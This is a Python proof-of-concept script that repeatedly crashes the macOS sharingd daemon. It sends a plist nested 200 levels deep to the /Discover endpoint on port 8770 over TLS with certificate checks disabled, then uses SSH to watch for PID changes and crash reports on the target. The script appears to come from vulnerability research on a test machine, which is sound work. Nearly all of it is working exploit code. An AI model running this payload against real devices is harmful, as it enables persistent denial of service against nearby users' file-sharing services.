#!/usr/bin/env python3
"""Test persistent DoS: send 5 consecutive crash payloads and track PID changes."""
import socket, ssl, time, subprocess

TARGET_IP = "fe80::34b3:e0ff:fe30:fc51"
SCOPE_ID = 19
PORT = 8770
DEPTH = 200
ROUNDS = 5

def build_payload():
    parts = ['<?xml version="1.0" encoding="UTF-8"?>', '<plist version="1.0">']
    for j in range(DEPTH):
        parts.append(f'<dict><key>k{j}</key>')
    parts.append('<string>trigger</string>')
    for j in range(DEPTH):
        parts.append('</dict>')
    parts.append('</plist>')
    body = '\n'.join(parts).encode()
    header = (
        f"POST /Discover HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Content-Type: application/octet-stream\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode()
    return header + body

def get_remote_pid():
    try:
        out = subprocess.check_output(
            ["ssh", "arash@192.168.0.16", "pgrep -x sharingd"],
            text=True, timeout=10
        ).strip()
        return int(out.split('\n')[0]) if out else None
    except:
        return None

def send_crash():
    try:
        raw = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        raw.settimeout(10)
        raw.setsockopt(socket.SOL_SOCKET, 0x1104, 1)
        raw.connect((TARGET_IP, PORT, 0, SCOPE_ID))
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        tls = ctx.wrap_socket(raw, server_hostname="localhost")
        tls.sendall(payload)
        tls.settimeout(3)
        try:
            r = tls.recv(4096)
            return "response" if r else "no_response"
        except:
            return "no_response"
        finally:
            try: tls.close()
            except: pass
            try: raw.close()
            except: pass
    except Exception as e:
        return f"error: {e}"

payload = build_payload()
print(f"Payload size: {len(payload)} bytes (depth={DEPTH})")
print(f"Target: [{TARGET_IP}]:{PORT} (scope {SCOPE_ID})")
print(f"Rounds: {ROUNDS}\n")

pid_before = get_remote_pid()
print(f"Initial PID: {pid_before}\n")

pids = [pid_before]

for i in range(1, ROUNDS + 1):
    print(f"=== Round {i}/{ROUNDS} ===")
    result = send_crash()
    print(f"  Send result: {result}")
    
    # Wait for crash + respawn
    time.sleep(4)
    
    pid_after = get_remote_pid()
    print(f"  PID: {pids[-1]} -> {pid_after}")
    
    if pid_after and pid_after != pids[-1]:
        print(f"  [CRASH] PID changed!")
    elif pid_after == pids[-1]:
        print(f"  [ALIVE] Same PID (no crash or already crashed)")
    else:
        print(f"  [DOWN] sharingd not running!")
    
    pids.append(pid_after)
    print()

print("=" * 50)
print("SUMMARY")
print("=" * 50)
crashes = sum(1 for j in range(1, len(pids)) if pids[j] and pids[j-1] and pids[j] != pids[j-1])
print(f"PID changes (crashes): {crashes}/{ROUNDS}")
print(f"PID sequence: {' -> '.join(str(p) for p in pids)}")

# Check IPS count
try:
    ips_count = subprocess.check_output(
        ["ssh", "arash@192.168.0.16", "ls ~/Library/Logs/DiagnosticReports/sharingd-*.ips 2>/dev/null | wc -l"],
        text=True, timeout=10
    ).strip()
    print(f"Total .ips crash reports on target: {ips_count}")
except:
    pass
